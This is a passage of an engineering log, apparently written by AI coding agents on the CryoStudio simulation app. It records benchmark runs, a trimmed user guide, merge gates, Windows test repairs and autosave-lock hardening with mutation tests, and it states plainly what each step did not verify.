  - `CRYO_GPU_CHUNK=uniform` (`[chunk=uniform]`): `0.5mm |dT|inf=7.840e-04 K headroom=1.276x`, still the same FAIL, same on tip and main.

**P22 - E16 Waterblock qualification, explicit Adaptive case**

Commit `9a7aaa21051aa011e5ead49f39e8d33575467121`, build `native\build\dev-w64devkit-full\apps\cryostudio`. Command: three fresh processes of `cryostudio_e16_defaults_test.exe waterblock-explicit-adaptive`, nothing else running.

| Run | seconds | peakWorkingSetBytes | qualified | channelConverged | outerIterations |
| --- | --- | --- | --- | --- | --- |
| 1 | 42.6066 | 186,318,848 | 1 | 1 | 24 |
| 2 | 42.7989 | 186,089,472 | 1 | 1 | 24 |
| 3 | 42.6016 | 186,134,528 | 1 | 1 | 24 |

Each run printed `ok=1 ... cells=23670 levels=3 resolution=2 ... warning=E16_RESOLUTION_UNMET`, `Tmax=364.12404819088715 TbaseAvg=358.36436190927083`, identical in all three. Envelope (at most 45 s and 512 MiB): met, with 2.2 s of margin on time.

**P24 - Adaptive geometry preparation before and after platform step P5**

Command, per commit: `powershell -File scripts\native\qualify-e16.ps1 -BuildDir <worktree>\native\build\dev-w64devkit -OutDir <scratch folder outside the repository>`, default 3 repeats, run from each commit's own checkout (`sourceCommit` in `summary.json` matched `750efbb8...` and `f8a3f010...`). Both runs ended with `E16 named workload budget failed; inspect summary.json` and exit 1 because of `sample-e0` alone (below); `summary.json` was written for both and its `pass` is false for both. Replay identity (input, result, binary hashes) held across repeats for every case and method on both.

`milliseconds.prepareGeometryAndAssignments` for method `adaptive` (the three repeats differ by less than 1 ms; value shown is repeat 1):

| Workload | Before `750efbb8` | After `f8a3f010` | Ratio | Linux before to after (handoff P24 row) |
| --- | --- | --- | --- | --- |
| `sample-e0` | 360.4 ms | 95.4 ms | 3.8x | 191.3 to 52.8 ms |
| `contact-assembly` | 18.6 ms | 9.4 ms | 2.0x | 9.3 to 4.8 ms |
| `curved-cavity` | 46.5 ms | 20.2 ms | 2.3x | 24.3 to 10.8 ms |

The speedup ratios match Linux (3.6x, 1.9x, 2.25x); the absolute times are about 1.8x higher on this CPU and compiler. The handoff table's plain-`double` figures were not measured here.

Script budget verdicts (`workloadBudgets`, method `auto-default`, median `totalSolvePath` against 5000 ms, peak against 536,870,912 bytes):

| Workload | Before median ms / peak bytes / pass | After median ms / peak bytes / pass |
| --- | --- | --- |
| `sample-e0` | 7568.689 / 389,107,712 / false | 5233.259 / 388,964,352 / false |
| `contact-assembly` | 178.01 / 52,203,520 / true | 118.51 / 52,125,696 / true |
| `curved-cavity` | 523.546 / 57,720,832 / true | 276.281 / 57,843,712 / true |

`resolutionTargetMet` was true for all six rows. `sample-e0` fails the 5000 ms budget on this machine at both commits (5233 ms after P5, 233 ms over); memory is within budget everywhere. The budgets are recorded on the other host; whether a 10900K should be held to them is the owner's call.

**Result by id**

- P3: failed, as on main - `gpu::plate_couple_parity` 0 of 20 on the tip and 0 of 20 on main `195252e`; no fallback in any solve; the 0.5 mm self-rerun hashes differ deterministically from the first solve while iteration counts match; `CRYO_GPU_PRECOND=cheb` and `CRYO_GPU_CHUNK=uniform` both still fail the same check on both commits.
- P22: passed - 42.6066, 42.7989 and 42.6016 s, peak at most 186,318,848 bytes, `qualified=1`, `channelConverged=1`, 24 outer iterations in all three runs (envelope 45 s and 512 MiB; i9-10900K, not the i9-13900K of the records).
- P24: measured - preparation 360.4 to 95.4 ms (`sample-e0`), 18.6 to 9.4 ms (`contact-assembly`), 46.5 to 20.2 ms (`curved-cavity`); the script's budget verdict is failed on `sample-e0` at both commits (7568.7 ms before, 5233.3 ms after, against 5000 ms).

Not executed here: P23, P26 and P27 (no repository command, or a GUI is needed).

### 1D.10 — The getting-started guide is trimmed (2026-11-25, Linux aarch64, branch `agent/e17/1d.10-guide-trim`, IN REVIEW)

The owner's words, on being told that an accuracy caveat did not fit under the guide's word limit (ruling 56): "Let's have a Haiku subagent trim the whole thing. Intimidatingly verbose text is also bad user experience." This step trims `docs/user/getting-started.md` and adds the caveat. `docs/user/solidworks-export.md` is not changed; that the owner meant the getting-started guide and not both guides is [F]'s reading.

How it was done. A Haiku agent trimmed the guide under a task that listed the facts a new user needs (each step, each value, each warning), with the rule that a bold span is copied exactly and never invented. A Sonnet agent then ticked every listed fact, compared the numbers of the two files, ran `cryostudio::help_docs` and read the result as a new user would; the trimmer fixed what it found. Three rounds gave 762, 746 and 727 words. The checker's findings were real ones: "run again" could be read as the top bar's "▶ Run", which solves the cycle only; "In Results" could be read as the Results tab, which holds cycle results; "the result you are looking at" had become "the open result"; and the centre view toolbar had gone from the "Place inlet" sentence. After round 3 the checker judged that no sentence was padding and that the rest of the length was required facts.

[F] then edited the result, for two reasons. The trimmed text had become long sentences joined by semicolons, which is short but not easy to follow against a timer. And the last three findings above were still open. The edit puts section 2 and both routes of section 3 into numbered steps, with the results as a list (list marks are not counted as words), restores the words the checker named, and moves the explanations (what the template set, the hand check, the accuracy caveat) after the steps of section 2.

What the guide no longer says, by [F]'s decision:

- The tour of the cards in "Check what the template set". Fourteen labels are no longer named: "Material", "Copper — k = 390 W/(m·K)", "Discretization", "Coolant phase", "Coolant fluid", "Water (R718)", "Inlet temperature", "Inlet pressure", "Port regions", "Plate sim", "Channel count", "Save As...", "Open..." and "Open Recent". The template's values that the hand check uses stay (copper, water at about 26.9 °C and 20 g/s, 200 W).
- The inlet pressure of 2 bar and the 12 × 10 mm size of the load.
- Where each card sits on the screen (left column, right column, the full-width button).
- That "Total ΔP" rises and "T max" falls at 40 g/s.
- That the top bar's Save reads `Save*` while changes are unsaved, and that Save As, Open and Open Recent are in the File menu.

What it now says that it did not: the accuracy caveat. "A Uniform run has no Resolution check, so it does not check its own accuracy. T max was measured about 0.2 K below a run at half the voxel size, and that finer run is not the limit either." The numbers are those of ruling 56 and of the notice in the app.

Every warning that stops a mistake stays: the top bar's Run solves the cycle only; the channel card is titled for refrigerant although the coolant is water; the generator keeps the port controls disabled until Detach; an even-pass serpentine has both ports at one end; and "Link to Plate Lab" overwrites an applied duty. The values of spec 1D test 9 stay: about 29.2 °C, and about 28.0 °C at 40 g/s.

The word limit. `cryostudio::help_docs` now asks for under 800 words where spec 1D test 3 says 900, so that the guide does not grow back. That is [F]'s decision (ruling 58), for the owner to confirm. Step 1D.6, which fixes the guide from the tester's report, has 55 words of room.

Commands and the output relied on:

- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::help_docs' --output-on-failure`: `100% tests passed, 0 tests failed out of 1`. It checks that every bold span of both guides is a whole string literal of the native sources, the word limits and the links.
- Negative control for the count: with the limit set to 744 the same test prints `FAIL: 1D test 3: getting-started.md is under 744 words — 744 words`. The limit was then set to 800.
- The count before the step is 898 (ruling 56).

Not verified: nobody has followed the trimmed guide in the app, on any machine; the tester of step 1D.6 is the first. Where a control sits was not looked at in a window; the labels are checked by the test, and the two that the checker found ambiguous were checked against the sources (`top_bar.cpp` for "▶ Run", `results_panel.cpp` and `view_registry.cpp` for "Results").

### Wave 28 merged (2026-11-25, Linux aarch64)

Merged into the integration branch: 1A.4 (PR #168) and 1D.5 (PR #169), both built by the Windows session; 1D.10 (PR #170), built here; and the docs-only branch `agent/e17/windows-battery-run` with the two Windows evidence entries above (no pull request: it changes no code). Ruling 59 accepts the three steps. The two Windows pull requests were verified here under rule S18 of the handoff document: gates on the head, an independent review, then an agent that tries to refute each blocking finding.

Gates, Linux aarch64, GCC 13 (304 tests registered; the 29 `spirv_current::*` tests are disabled on Linux, so 275 run):

| Tree | Native | Cross-compile | Web |
|---|---|---|---|
| 1A.4 head `4a558516` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | not run (ruling 47) |
| 1D.5 head `23ff9809` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | passed (137 files, 2,125 tests) |
| 1D.10 head `58c53919` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | not run (ruling 47) |
| Merged tree `d01bb854` | `100% tests passed, 0 tests failed out of 275` | `wincross compile check PASSED` | passed (137 files, 2,125 tests, all 48 goldens match) |

The 1D.5 head that merged is `a5c5d882`, one commit after the head the gates ran on. That commit changes a comment and one string of `scripts/native/release.ps1` and one sentence of `docs/RELEASE-NOTES.md`; the merged tree's gates cover it.

1A.4 on Linux, which is the first compile and first run of its POSIX side:

- `cryostudio::document_session` passed (3.5 s in the gate run), with the POSIX lock, the inode check, `gmtime_r` and the 0700 permission cases executed and none skipped. The three recent-list cases that fail on Windows pass here.
- `gpu::window_lifecycle` passed (5.6 s in the gate run), with `recovery_scan` and `recovery_clean`; so spec 1A test 9 ran under ctest here, which it could not on the Windows machine.
- `cryostudio::run_history_session` passed, with the 2E test 7 autosave case.
- The build log has no warning in a file the change touches.
- Serialize timing, the line the test prints on the merged tree: `autosave timing: cpu-evap-import.design.json + cpu-evap.stl: 1587823 bytes, serializeDesignCopy median 9.27 ms (min 9.16, max 10.88), interval 60 s`. The spec reviewer measured a median of 10.10 ms (min 10.01, max 11.42) on a quieter machine; the gate runs under load printed medians of 71.36, 120.44 and 126.62 ms. The interval is 60 s in every case.

The three reviews of 1A.4 (Opus, high effort, one lens each) and what became of their findings:

| Finding | Reviewer's severity | After the refuting agent | Goes to |
|---|---|---|---|
| tests-1: an autosave that fires a lifecycle hook and marks the document saved passes every test | blocking | non-blocking: the mutation passes, the code as written does neither | 1A.8 |
| tests-2: no test runs the shell's bindings in `autosaveTick` and `recoverAutosave` | blocking | non-blocking: three mutations pass, the code as written is right | 1A.8 |
| tests-3: the order of the deletes is not checked | blocking | non-blocking: two mutations pass, the code's order is right | 1A.8 |
| tests-4: the "no `CryoStudio` folder" check of the window test is wrong on Windows | non-blocking | | P6 |
| tests-5, safety-2: `O_CLOEXEC` and the inode check of the POSIX lock are not tested | non-blocking | | 1A.8 |
| safety-1: two instances starting together can race for a fresh lock | non-blocking | | 1A.8 |
| safety-3: an autosave stays after an undo back to the saved state | note | | 1A.8 |
| safety-4: one entry that is not valid UTF-16 may hide every candidate (Windows, by reading) | note | | 1A.8 |
| spec-3: the Save As default goes through a byte-by-byte widening in the Windows dialog | non-blocking | | 1A.8 |
| spec-1, tests-6: the record says the timing was taken 11 times; the test takes it 5 times | non-blocking | | ruling 59 (c) |
| spec-2: no Linux timing in the record | non-blocking | | this entry |
| spec-4: the lock is kept until a clean exit, against the spec's wording | note | | accepted, ruling 59 (b) |

What the reviewers ran, beyond reading:

- Mutations of the change, one at a time, each rebuilt and tested. Caught by the tests: the delete removed from `discardOwnAutosave`; the scan offering a session whose lock is held; the `flock` skipped; `LOCK_SH` in place of `LOCK_EX`; the writer writing a `.cryoruns` file. (The drain removed is the builder's own control, on Windows.) Not caught, and carried to 1A.8: the five behind tests-1 to tests-3, `O_CLOEXEC` removed, and the inode check removed.
- `cryostudio::document_session` 200 times at 16 in parallel and 200 times at 48 in parallel, on a machine already loaded: 400 of 400 exit 0. `cryostudio::run_history_session` 50 of 50. `gpu::window_lifecycle` 15 of 15.
- A ThreadSanitizer build of the document session test, 30 runs at 15 in parallel, no report. Instrumented: `document_session.cpp`, the test, `window_startup.cpp`, `plate_import.cpp`, `export_write.cpp` and `project_file_io.cpp`; the other libraries were not.
- A crash end to end: the app with the largest design wrote a 1,587,823-byte autosave, a meta file and a lock about 60 s after start; after `kill -9`, three instances started together, exactly one printed `recovery: 1 candidate` and the other two `0 candidates`.
- A two-process run for 30 s, one process starting sessions and the other scanning without pause: `B: scans=387422 candidates=0` and `A: starts=3018 startFailures=12 lostOwnFiles=0`. No live session was offered or lost a file; the 12 failed starts are finding safety-1. With the inode check removed the same run gives `lostOwnFiles=2`.
- Odd folders: a symbolic link in place of an autosave, of a lock or of a leftover leaves its session untouched and the file it points at intact; a damaged meta, a 2 MB meta and a meta whose path holds NUL, `..` and printf specifiers are offered with no or harmless metadata; a read-only state folder turns autosave off with an error and no exception.

1D.5: one Opus reviewer read the script against the handoff entries B21 to B24 and the code that opens the guides. Approved, with three wording findings, fixed in `a5c5d882`. `pwsh` is not installed here, so the script was not parsed on this machine; the Windows builder's entry records that it parses with 0 errors.

Not verified here: any `_WIN32` path at run time; the recovery prompt, its three buttons, the recovered title and the Save As default in a window; the release lane with the docs copy; the trimmed guide followed by a person in the app. The Windows session's tests ran on its own heads, so nothing on Windows has run on the merged tree.

### P6 — Windows repairs to three tests (2026-11-25, Linux aarch64, branch `agent/e17/p6-windows-test-repairs`, IN REVIEW)

Ruling 59, part (j). Code commit `b363fd4e`; a docs-only evidence commit follows it. Files changed: `native/apps/cryostudio/tests/document_session_test.cpp`, `native/apps/cryostudio/tests/plate_panel_model_test.cpp`, `native/apps/cryostudio/window_lifecycle_e2e.cmake`, `native/apps/cryostudio/CMakeLists.txt` (one line and a comment). No product code, no contract header. **None of the three repairs was executed on Windows.** Each rests on a reading of the code and, where it could be run here, a scratch control. The Windows session has to run the three tests to confirm them.

**Repair 1, three recent-list cases of `cryostudio::document_session`.**

- Diagnosis, checked against the code. `RecentFiles::load` reads the file, repairs invalid UTF-8 with `replaceInvalidUtf8`, and parses with `nlohmann::json::parse(cleaned, nullptr, false)`; a parse failure gives a non-array and the list is empty. Case 1 put `utf8(root)` raw between quotes; on Windows that text holds `C:\Users\...`, and `\U` is not a JSON escape, so the whole file fails to parse. Case 2 had the same defect with `utf8(first)`. Case 3 builds its JSON with `dump()` (valid), but `normalizedRecentPath` returns `pathToUtf8(native.lexically_normal().make_preferred())`, so on Windows the stored `root/odd-...` comes back with backslashes, and the old expectation `utf8(root) + "/odd-..."` has a forward slash. The diagnosis holds and the loader is correct; the defect is in the tests.
- Change. Case 1: the folder is `nlohmann::json(utf8(root)).dump()` with its closing quote removed, then `/bad\xff.json"` and the rest are appended by hand (the raw `\xff` byte stays, since `dump()` refuses invalid UTF-8). Case 2: the first entry is `nlohmann::json(utf8(first)).dump()`; the overlong `\xc0\xaf` stays raw. Case 3: the file content is unchanged (forward slash, through `dump()`); the expectation is `utf8(root / u8"odd-\uFFFD.json")`, the same `std::filesystem` path and `utf8()` helper the other cases use. `root` comes from `temp_directory_path()` and is already what the loader returns for its siblings (the cases for `first` and `second` rely on it), so the expectation follows from `lexically_normal` and `make_preferred`. Each case still tests the same thing on both platforms; no `#ifdef`, no check weakened.
- Control run here: `/home/jiachengliu/cryo-baseline/w29/scratch/p6_json.cpp` mirrors the loader (`replaceInvalidUtf8`, then `parse(..., nullptr, false)`, drop of U+FFFD entries when repaired) on old and new text with the folder `C:\Users\tester\AppData\Local\Temp\x`. Output: `case1 old: -1` (whole file rejected), `case1 new: 3`, `case2 old: -1`, `case2 new: 1`, `case3 json: 1`. The 3 of case 1 is the two valid entries plus `relative.json`, which `is_absolute` drops later in the loader and the scratch program does not mirror; the invalid-UTF-8 entry, the number and the null are dropped as intended. On Linux `make_preferred` does nothing, so case 3 cannot be shown to change here; that is by reading only.
- Here: `ctest -R cryostudio::document_session` Passed.

**Repair 2, `cryostudio::plate_panel_model` under GCC 16.1.**

- Diagnosis. The Windows build stopped at this one object with `variant:1709:24: ... PlateChannelsUI::inlet ... may be used uninitialized [-Werror=maybe-uninitialized]` and the same for `outlet`, at the block of acceptance test 10 (the generator lock). `inlet` and `outlet` are `std::optional<PortRegion>` (`app_state.hpp:152`), `PortRegion` is a `std::variant`; the assignment `channels.inlet = cryo::PortBox{...}` into the default-constructed (disengaged) optional goes through the optional-assignment path that GCC 16 misreads. A false positive; the build makes it an error.
- Change. `channels.inlet.emplace(cryo::PortBox{...})` and the same for `outlet`, with a comment that says why (GCC 16.1, `-Werror=maybe-uninitialized`, 2026-11-25). `emplace` on a disengaged optional constructs the variant in place and has no assignment path. Designated initializers were not used: `PlateChannelsUI` has many members, and skipping them risks a missing-field warning.
- Same pattern elsewhere, listed and not changed (the Windows build compiled all of them, with `-k 0`): bare `PortBox` or `PortSphere` assigned into an optional member in `native/libs/app/src/plate_geometry.cpp:123-124` (the tests under `native/libs/app/tests/` assign `PortRegion{...}` instead and are not listed), `native/libs/plate/src/cold_plate_generator.cpp:582`, `native/libs/plate/tests/adaptive_channels_test.cpp:34-35,56-57,80-81`, `singlephase_unit_test.cpp:1091-1092,1383-1384`, `adaptive_rebind_test.cpp:89`, `native/libs/coupled/tests/adaptive_station_test.cpp:60`, `native/apps/cryostudio/tests/e16_benchmark.cpp:98-99`, `plate_import_test.cpp:230-231`, `export_stamp_test.cpp:487-488`, `plate_cli_json_test.cpp:123-124,158-159`, `port_placement_model_test.cpp:684`, and in `plate_panel_model_test.cpp` itself lines 1315-1316 and the `PortSphere` assignment in the 2B.5 block above the changed one. Some of these members may not be `optional<PortRegion>`; I did not check each declaration. If the Windows build trips on another one, it is the same one-line repair.
- Here: GCC 13 does not reproduce the warning, so that the file compiles under GCC 16.1 is **not verified on this machine**. `ctest -R cryostudio::plate_panel_model` Passed; wincross PASSED (a compile with mingw-w64 of the same tree).

**Repair 3, `gpu::window_lifecycle`.**

- Diagnosis. The old last block failed when any of the four default state folders existed. On Windows `resolveCrashDir` (`crash_handler.cpp:55`) always runs `CreateDirectoryA` on `%APPDATA%\CryoStudio` and `crashes` below it, and `resolveIniPath` (`window_app.cpp:115`) creates the same folder for `imgui.ini`, so the check fails whatever the run did. The names to assert come from `document_session.cpp`: the recent list is `stateDirectory / "recent.json"` (line 165) and the autosave folder is `stateDirectory / "autosave"` (line 877).
- Change. The block now loops over the same four folders and, in each, fails if `recent.json` or `autosave` exists, naming the path found. The three per-case `TIMEOUT 20` became `TIMEOUT 60`.
- Time limit of the ctest. The script has 14 cases (`basic`, `workshop`, `open_design`, `gpu_honored`, `active_worker`, `staging_error`, `open_error`, `staging_conflict`, `close_unsaved`, `close_clean`, `open_without_recent_state`, `open_with_recent_state`, `recovery_scan`, `recovery_clean`) and 110 frames in all (4 x 2, one of 60, 3 x 2, 2 x 8, 2 x 2, 2 x 8; the three failure cases are counted at 2 frames, which overstates them). Windows cost, at the rule 0.5 s a frame and 2 s a case: 110 x 0.5 + 14 x 2 = 55 + 28 = 83 s; twice that is 166 s; rounded up to a multiple of 30 gives 180 s. The ctest `TIMEOUT` goes from 90 to 180. A time limit is not a tolerance on a result. Why a frame takes about 0.48 s on the i9-10900K (29 s for 60 frames of `active_worker`, with the base binary as well; about 5 s for the whole test here) is **not known**.
- Control run here: `/home/jiachengliu/cryo-baseline/w29/scratch/p6_ambient.cmake` holds the new block, extracted from the script by `sed`, and runs against a scratch environment root. Folder with only `crashes/` and `imgui.ini` (the Windows case): `ambient check passed`, exit 0. `xdg/CryoStudio/recent.json` planted: `A frame-limited run wrote recent.json to ambient state: .../xdg/CryoStudio/recent.json`, exit 1. `home/.local/state/CryoStudio/autosave` planted: `A frame-limited run wrote autosave to ambient state: .../autosave`, exit 1. Empty folders: passed, exit 0.
- Here: `ctest -R gpu::window_lifecycle` Passed (3.72 s) with the real script.

**Commands and the output relied on.**

- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::document_session|cryostudio::plate_panel_model|gpu::window_lifecycle'`: `100% tests passed, 0 tests failed out of 3`.
- `gates.sh <worktree> native` on `b363fd4e`: `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED`.
- `wincross.sh <worktree>`: `wincross compile check PASSED`.
- Web gate: not run; nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Not verified: all three tests on Windows (the first, the second's GCC 16.1 compile, the third's 60 s and 180 s limits on the i9-10900K); the effect of `make_preferred` on case 3 (a no-op on Linux); the other port assignments listed above under GCC 16.1.

### 1A.8 — Autosave coverage and hardening (2026-11-25, Linux aarch64, branch `agent/e17/1a.8-autosave-hardening`, IN REVIEW)

[F] ruling 59, parts (a), (b), (d) and (k). Built from `agent/e17/p6-windows-test-repairs`. Code commit `fd9c293f`; the commit after it changes only docs. Files changed: `native/apps/cryostudio/document_session.hpp` and `.cpp`, `window_app.cpp` (only `autosaveTick` and `recoverAutosave`), `win32_dialog.cpp` (one line), `tests/document_session_test.cpp`, and the records. No `CMakeLists.txt` change, no new file, no contract header (no E17-F1 row), and no change to the autosave files' names or format: a session written before this step is still offered.

**What moved (A1).** Two functions without ImGui, declared at the end of `document_session.hpp` and defined at the end of `document_session.cpp`:

- `AutosaveTickResult tickWindowAutosave(AutosaveSession&, const AppState&, const WindowDocumentSession&, const std::optional<std::string>& recoveredFrom, double now, bool itemActive, bool documentEditOpen)`. It builds the tick's inputs as `autosaveTick` did (`itemActive || documentEditOpen`, `documentDirty`, `documentKey`, `serializeDesignCopy`, the active path or else the recovered-from path), calls `tick` and returns its result. The `AppState` is const, and no `DocumentSession` is passed in.
- `bool recoverWindowAutosave(AutosaveSession&, AppState&, WindowDocumentSession&, std::optional<std::string>& recoveredFrom, const std::string& sessionId, std::string& error, std::string& adoptError)`. It is the body of `recoverAutosave` with the same three error texts. A failed adopt still returns true and puts its reason in `adoptError`.
- `window_app.cpp` keeps what reads ImGui or prints. `autosaveTick` prints the reports, then passes `ImGui::GetTime()`, `ImGui::IsAnyItemActive()` and `st.documentEditOpen` to the first function, and does nothing after the call. `recoverAutosave` calls the second function and prints the two log lines with the same text (`recovery: <adopt error>` on stderr, `recovery: recovered session <id>` on stdout).
- Why `document_session.cpp` and not `window_startup.cpp`: `window_startup.cpp` is also compiled into `cryostudio_window_startup_test` and `cryostudio_window_staging_test`, and they do not compile `document_session.cpp`. A call from `window_startup.cpp` into `AutosaveSession` would not link there without a `CMakeLists.txt` change that this step does not own. Every target that compiles `document_session.cpp` already links `cryo_app`. The header's banner now says that these two bindings are the one part of the file that takes an `AppState`.

**New cases in `cryostudio::document_session`.**

- `autosaveTickBinding` (A2) runs `tickWindowAutosave` with a real `AppState`. The design has an unknown key, `vendorNote`, inside `plate.transient` (the probe of 1B.7's K1 cases), and the edit removes that block. The case holds:
  - each hold-back boolean alone gives `Busy` and writes no file, and with both false the autosave fires;
  - after the autosave, the recording hooks on a `DocumentSession` logged nothing, `documentDirty()` and `documentKey()` are what they were, and no `.cryoruns` file exists under the test folder;
  - the meta's original path is the active path;
  - putting the block back by value reads clean, so the saved state is still the opened one;
  - after that edit back, `serializeDesignCopy()` equals the opened bytes with `vendorNote`. Had the autosave called `serializeDesign`, the backing document would have been patched with the block removed and the key lost. This is observable through the public `AppState` API, so nothing in `native/libs/app` changed;
  - B2 on the real path: the next due tick gives `Clean`, deletes the autosave and the meta, and keeps the lock;
  - the meta holds the active path when there is an active path and a recovered one, the recovered path when there is no active path, and null when there is neither.
- `autosaveRecoverBinding` (A2): four crashed sessions: a good one with a non-ASCII original path, another good one, one whose autosave is removed after the scan, and one whose autosave is not a design. A live session R holds an autosave of its own.
  - Three failures: an unknown id gives `Recover: the autosave is no longer available`, the unreadable one gives text that starts `Recover: cannot read the autosave `, and the one that does not load gives text that starts `Recover: the autosave cannot be opened: `. After each, the design bytes, the dirty bit, the active path, the recovered-from path, R's own autosave, the four held candidates and the candidate's meta and lock are unchanged.
  - Recover: `documentDirty()` is true, the candidate's design was loaded, the active path is empty, the recovered-from path is the meta's `originalPath`, R's autosave file holds the candidate's bytes (R's previous autosave is gone), R's meta holds the original path, and no file of the candidate remains.
  - The other candidates are released and still on disk: a new session's scan is offered them and does not offer R, whose files stay.
  - A due tick on the recovered design gives `Unchanged` and leaves the adopted autosave in place (B2 does not delete it).
  - After R is destroyed (a second crash), a new session is offered R with the original path and the recovered bytes.
- `autosaveDeleteOrder` (A3). The new test-only hook is `AutosaveSession::setDeleteHookForTest(std::function<void(int step)>)`, with steps `kDeletedAutosave`, `kDeletedMeta` and `kDeletedLock`. It runs on the calling thread after each delete of this session's own files and is empty in the app, as the writer hook is. From inside the hook the case checks:
  - after the autosave is deleted, the meta and the lock exist;
  - after the meta is deleted, the lock exists, and a second `AutosaveSession` on the same folder scans 0 candidates and the lock is still there afterwards;
  - at step 3, nothing of the session is left.
  - `discardOwnAutosave` gives steps `{1, 2}` and `finish` gives `{1, 2, 3}`.
- `autosaveStaleAfterUndo` (B2):
  - a due check with the design back at its saved state deletes the autosave and the meta, and keeps the lock;
  - a redo to exactly the deleted state is written again, because the last key was forgotten;
  - with a write held in flight by the writer hook, which waits on a flag the test sets, a due clean check returns `Busy`, and `writeInFlight()` is still true when it returns, so it did not wait;
  - the held write then lands, and the next due check deletes it.
- `posixLockDetails` (A4 and B1; `#ifndef _WIN32`, the O_CLOEXEC part also `#ifdef __linux__`). The new test-only hook is `AutosaveSession::setLockHookForTest(std::function<void(const path&)>)`. It runs in every POSIX lock acquire of the session, between the open and the flock, and is never called on Windows.
  - O_CLOEXEC: `/proc/self/fd` gives exactly one descriptor that links to this session's lock, and its `fcntl(F_GETFD)` has `FD_CLOEXEC`. The same holds for a held candidate's lock.
  - The inode check on the start path: the hook unlinks the starting lock file and creates a new file at that name. `start()` fails with "held by another process" and the session is not enabled; a later start works.
  - The inode check on the scan path: the hook unlinks the lock of a dead paired session and of a dead unpaired one, creates a new file at each name and holds its `flock` from another descriptor (another instance). The scan takes 0 sessions, and every file of both sessions is still there. Once that holder is closed, the next scan is offered the paired session.
  - B1, the start race: the hook of a starting session runs a full scan from a second session between the create and the flock. That scan is offered 0 sessions, the start succeeds, and only `session-<id>.lock` is left in the folder.
  - B1, leftovers: four `starting-*.lock` files are planted: an old free one, a young free one, an old one whose flock is held, and an old free one with the id of a real crashed session. The scan is offered exactly the real session, deletes the two old free files, and leaves the young one and the held one. After the holder lets go, the next scan deletes the held one.

**Repairs.**

- B1 (safety-1). On POSIX, `start()` calls `SessionLock::acquireNew`: `open("starting-<id>.lock", O_RDWR|O_CREAT|O_EXCL|O_CLOEXEC|O_NONBLOCK)`, then `flock` and the inode check (shared with `acquire` in `lockOpened`), then `link` to `session-<id>.lock` and `unlink` of the starting name (review fix: `rename` would silently replace a live session's lock of the same id; `link` fails with `EEXIST`, which is `Busy`, and keeps the inode, so the `flock` stays held). A `Busy` or failed put into place removes the starting file it holds. A filesystem without hard links falls back to `rename` (since `b0363fbd` only when `link` fails with `EPERM`, `EOPNOTSUPP`, `ENOTSUP` or `ENOSYS`; see "[F]'s fixes" below). The Windows branch still takes the session name in one `CreateFileW` call.
  - The scan never reads `starting-*` as a session file. Before this step, `parseSessionFileName` already returned nothing for such a name, so a 1A.4 build leaves it alone.
  - What happens to a leftover after a crash between the create and the link (or between the link and the unlink, which leaves both names on one inode): the scan deletes a `starting-<id>.lock` only when its modification time is at least `kStartingLeftoverSeconds` (60 s) old and its flock can be taken. Without the age condition, a scan in the window between another instance's create and its flock would remove its fresh starting file, and that start would fail. The mutation below shows it.
- B2 (safety-3). In `tick`, a due check that finds the design not modified, while this session's files may exist (`ownFilesMayExist`, set when a write is queued or a candidate adopted), calls `removeOwnFiles`: the autosave, then the meta, then `lastKey.reset()`. `discardOwnAutosave` is the drain followed by the same function. The check sits after the `Busy` return, and only the UI thread queues, so nothing is queued or in flight when it runs, and it never waits.
- B3 (safety-4). `scan()` and the listing in `discardCandidate` convert each entry's name through `entryName`, which has its own `try`. An entry whose name throws is skipped alone. On POSIX the conversion never throws, so the behaviour here is the same; the scan cases pass unchanged. Compiled, not executed, on Windows.
- B4 (spec-3). `saveFileDialog` in `win32_dialog.cpp` uses `toWide(defaultName)`, and the comment says the name is UTF-8. Compiled by the cross build, not executed.

**B5, a correction to the 1A.4 record.** The 1A.4 entry says `serializeDesignCopy` was timed 11 times. The test times it 5 times: a loop `for (int i = 0; i < 5; ++i)` in `autosaveRecovery`, which prints the median `ms[2]`. The 1A.4 entry is not edited.

**Mutation log.** Each mutation is a one-line change, or a minimal change where one line cannot express it. Each is applied by `/home/jiachengliu/cryo-baseline/w29/scratch/mut/run.py` on top of `fd9c293f`. The script rebuilds `cryostudio_document_session_test`, runs it, and restores the file with `git checkout --`. The script's last `git status --porcelain` printed nothing. The logs are `run1.log` and `run2.log` beside it. Every mutation in the table exits 1. One more mutation from the first round is not in the table: changing the starting prefix to `session-x` still gave a name that `parseSessionFileName` rejects, so the behaviour stayed and the test passed (exit 0). It was replaced by the "blocks the session of its id" row. Six rows in `run1.log` did not build, because `-Werror` rejected the parameter the mutation left unused (m8, the two hold-back variants, the active-path meta row and the two Recover path rows). `run2.log` reruns them with a `(void)` cast, together with the replacement B1 row. The row added by the review fix (`rename` in place of `link`) was run by hand in the worktree on top of `fdebacfd` and restored with `git checkout --` (a first restore also removed the uncommitted fix, which was then applied again before the commit of the fix was made; no mutation was committed).

| Mutation | Case that fails | FAIL line (one of them) |
|---|---|---|
| m2, autosave and meta deletes swapped | delete order | `FAIL: delete order: after the autosave is deleted, the meta and the lock still exist` |
| m2, lock deleted before the files in `finish` | delete order | `FAIL: delete order: the lock goes last` |
| m4, `serializeDesign` in `tickWindowAutosave` | tick binding | `FAIL: binding: the autosave serialized with serializeDesignCopy, not serializeDesign (the backing document still holds the unknown key)` |
| m5, `markDocumentSaved` after a queued autosave (through `const_cast`) | tick binding | `FAIL: binding: an autosave leaves documentDirty() and the document key as they were` |
| m8, `inputs.itemActive = false` | tick binding | `FAIL: binding: an active ImGui item alone holds a due autosave back` |
| `documentEditOpen` dropped from the hold-back | tick binding | `FAIL: binding: an open document edit alone holds a due autosave back` |
| `itemActive` dropped from the hold-back | tick binding | `FAIL: binding: an active ImGui item alone holds a due autosave back` |
| meta path: always the active path | tick binding | `FAIL: binding: with no active path, the meta holds the recovered-from path` |
| meta path: the recovered path first | tick binding | `FAIL: binding: with an active path and a recovered one, the meta holds the active path` |
| the tick binding writes `<path>.cryoruns` | tick binding | `FAIL: binding: an autosave writes no .cryoruns file` |
| m9, Recover without `markDocumentUnsaved` | recover binding | `FAIL: recover binding: the recovered design reads modified` |
| Recover keeps the active path | recover binding | `FAIL: recover binding: the active path is empty` |
